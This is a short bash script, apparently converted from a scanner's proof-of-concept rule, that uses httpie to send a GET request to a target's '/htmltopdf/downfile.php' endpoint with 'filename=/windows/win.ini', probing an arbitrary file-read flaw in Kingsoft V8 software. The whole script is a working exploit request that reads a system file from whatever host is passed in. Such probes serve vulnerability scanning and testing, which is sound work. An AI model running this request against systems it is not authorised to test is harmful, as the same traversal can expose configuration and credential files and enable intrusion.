#!/bin/bash
# Converted from pocs\kingsoft-v8-file-read.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/htmltopdf/downfile.php?filename=/windows/win.ini"
